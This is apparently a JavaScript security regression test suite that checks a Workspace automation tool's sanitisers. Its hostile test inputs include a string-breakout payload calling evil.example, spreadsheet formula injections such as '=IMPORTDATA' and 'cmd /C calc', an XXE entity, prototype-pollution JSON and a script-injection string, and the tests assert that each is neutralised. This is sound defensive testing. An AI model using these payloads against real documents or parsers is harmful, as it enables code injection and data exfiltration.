import assert from 'node:assert/strict';
import JSZip from 'jszip';
import PizZip from 'pizzip';
import vm from 'node:vm';

import {
  assertSafeOoxmlEntries,
  jsLit,
  parseSafeJson,
  safeDriveId,
  safeSheetCell,
} from '../src/core/sec-guards.js';
import { createWorkspaceSession, getOrPickSession, importWorkspaceJson } from '../src/core/workspace-db.js';
import { buildBatchDocsAppsScript } from '../src/plugins/01-batch-docs/blueprint.js';
import { buildStarterTemplateDocxBlob, generateBatchDocxZip, validateCustomDocxTemplate } from '../src/plugins/01-batch-docs/docx-engine.js';
import { exportRowsToXlsxBuffer, parseSpreadsheetBuffer, rowsToCsvString } from '../src/plugins/01-batch-docs/spreadsheet-io.js';
import { buildBomSheetsAppsScript } from '../src/plugins/02-bom-cockpit/blueprint.js';
import { buildDriveGatekeeperAppsScript } from '../src/plugins/03-drive-gatekeeper/blueprint.js';
import { buildGmailLoggerAppsScript } from '../src/plugins/04-gmail-logger/blueprint.js';
import { safeJsonLdStringify } from './geo-templates.mjs';

export async function runSecurityV61RegressionSuite() {
  // 1. HIGH-02: Execute generated .gs blueprints inside isolated V8 VM with adversarial single/double quotes, backslashes & line terminators
  const hostileInput = "test\\'\" }; UrlFetchApp.fetch('https://evil.example'); //\n\r\u2028\u2029</script>";
  const gs1 = buildBatchDocsAppsScript({ sheetName: hostileInput, docTemplateId: hostileInput, rootFolderId: hostileInput });
  const gs2 = buildBomSheetsAppsScript({ stockTab: hostileInput, bomTab: hostileInput, ledgerTab: hostileInput });
  const gs3 = buildDriveGatekeeperAppsScript({ portalTitle: hostileInput, targetFileId: hostileInput, durationMinutes: 60 });
  const gs4 = buildGmailLoggerAppsScript({ gmailQuery: hostileInput, processedLabel: hostileInput, driveFolderId: hostileInput });

  let trapTriggered = false;
  for (const code of [gs1, gs2, gs3, gs4]) {
    const sandbox = {
      UrlFetchApp: { fetch: () => { trapTriggered = true; } },
    };
    assert.doesNotThrow(() => vm.runInNewContext(code, sandbox), 'Generated Apps Script V8 code must evaluate cleanly');
    assert.equal(trapTriggered, false, 'Adversarial config string must never break out of V8 string literal');
  }
  assert.equal(
    safeDriveId('https://docs.google.com/document/d/1AbCdEfGhIjKlMnOpQrStUvWxYz/edit', 'FALLBACK'),
    '1AbCdEfGhIjKlMnOpQrStUvWxYz'
  );
  assert.equal(safeDriveId("bad'id/../x", 'FALLBACK'), 'FALLBACK');
  assert.ok(jsLit('</script>').includes('\\u003c/script\\u003e'));

  // 2. HIGH-03: Drive Gatekeeper token-gated doPost, fail-closed Drive v3 lock, and LockService retry-safe sweeper
  assert.ok(gs3.includes('function doPost(e)'), 'Gatekeeper must activate strictly via doPost');
  assert.ok(gs3.includes('encodeURIComponent(fileId) + \'?supportsAllDrives=true\''), 'Drive v3 PATCH must encode fileId & support Shared Drives');
  assert.ok(gs3.includes('RETRY_REVOKE'), 'Sweeper must retain retry state on transient errors instead of failing open');

  // 3. HIGH-04: Formula injection sanitization across Sheets, CSV, and XLSX
  assert.equal(safeSheetCell('=IMPORTDATA("https://x")'), '\'=IMPORTDATA("https://x")');
  assert.equal(safeSheetCell('  +cmd|\' /C calc\'!A0'), '\'  +cmd|\' /C calc\'!A0');
  assert.equal(safeSheetCell(-42.5), -42.5);
  assert.equal(safeSheetCell('-42.5'), '-42.5');
  assert.equal(safeSheetCell('-1+1'), '\'-1+1');
  const csv = rowsToCsvString([{ Doc_ID: '=HYPERLINK("https://evil")', Amount: '@SUM(A1)' }]);
  assert.ok(csv.includes('"\'=HYPERLINK'), 'CSV exporter must neutralize leading formula triggers');
  assert.ok(gs4.includes('-label:"'), 'Gmail poller must exclude processed label from search query');
  assert.ok(gs4.includes('ALLOWED_ATT_EXT_'), 'Gmail poller must validate attachment extension');

  // 4. MED-01: OOXML macro, XXE entity, external relationship, {@rawXml}, and ExcelJS 1M-row range bomb guards
  const starterBuf = await (await buildStarterTemplateDocxBlob()).arrayBuffer();
  assert.doesNotThrow(() => validateCustomDocxTemplate(starterBuf));

  const macroZip = new PizZip(starterBuf);
  macroZip.file('word/vbaProject.bin', 'FAKE_MACRO');
  assert.throws(() => validateCustomDocxTemplate(macroZip.generate({ type: 'arraybuffer' })), /macro/i);

  const rawXmlZip = new PizZip(starterBuf);
  rawXmlZip.file('word/document.xml', '<w:document><w:body>{@UnsafeRawField}</w:body></w:document>');
  assert.throws(() => validateCustomDocxTemplate(rawXmlZip.generate({ type: 'arraybuffer' })), /rawXml/i);

  const dtdTag = '<!' + 'ENTITY xxe "test">';
  assert.throws(() => assertSafeOoxmlEntries([['word/document.xml', () => dtdTag]], 'docx'), /XXE|DOCTYPE/i);
  assert.throws(
    () => assertSafeOoxmlEntries([['xl/workbook.xml', () => '<definedNames><definedName>Sheet1!$A$1:$XFD$1048576</definedName></definedNames>']], 'xlsx'),
    /oversized Excel range/i
  );

  // 5. MED-02 & F2: Cross-plugin session isolation in getOrPickSession
  const batchSes = await createWorkspaceSession({ pluginId: 'batch-docs', title: 'Batch Session Isolation Test', preset: 'b2b-quotes' });
  const pickedForBom = await getOrPickSession({ sessionId: batchSes.id, pluginId: 'bom-cockpit', preset: 'uk-ca-nj' });
  assert.equal(pickedForBom.pluginId, 'bom-cockpit', 'getOrPickSession must never return a batch-docs session for bom-cockpit');

  // 6. LOW-02 & LOW-03: Prototype pollution stripping, JSON-LD escaping, and duplicate ZIP filename deduplication
  const cleanObj = parseSafeJson('{"ok":1,"__proto__":{"polluted":true},"constructor":{"bad":1}}');
  assert.equal(({}).polluted, undefined);
  assert.equal(cleanObj.ok, 1);

  const parsedCsv = await parseSpreadsheetBuffer(new TextEncoder().encode('__proto__,Doc_ID\nhack,QT-1\n').buffer, 'p.csv');
  assert.equal(parsedCsv[0].Doc_ID, 'QT-1');
  assert.equal(({}).hack, undefined);

  await assert.rejects(() => importWorkspaceJson('{"folders":[],"sessions":[]}'), /Invalid workspace/);

  const dupZip = await generateBatchDocxZip({
    rows: [
      { Doc_ID: 'QT-104', Company: 'SameCorp' },
      { Doc_ID: 'QT-104', Company: 'SameCorp' },
    ],
    meta: { docHeading: 'TEST' },
  });
  const dupLoaded = await JSZip.loadAsync(await dupZip.arrayBuffer());
  assert.ok(dupLoaded.files['QT-104_SameCorp.docx'] && dupLoaded.files['QT-104_SameCorp_2.docx'], 'Colliding ZIP filenames must be deduplicated');

  const safeLd = safeJsonLdStringify({ x: '</script><script>alert(1)</script>' });
  assert.ok(!safeLd.includes('</script>'), 'JSON-LD serializer must escape angle brackets');

  const safeXlsx = await exportRowsToXlsxBuffer([{ Doc_ID: '=CMD()', Company: 'Acme' }], 'Safe');
  const readSafe = await parseSpreadsheetBuffer(safeXlsx, 'safe.xlsx');
  assert.equal(readSafe[0].Doc_ID, '\'=CMD()');

  console.log('ALL V6.1 SECURITY HARDENING & SESSION ISOLATION REGRESSION TESTS PASSED!');
}
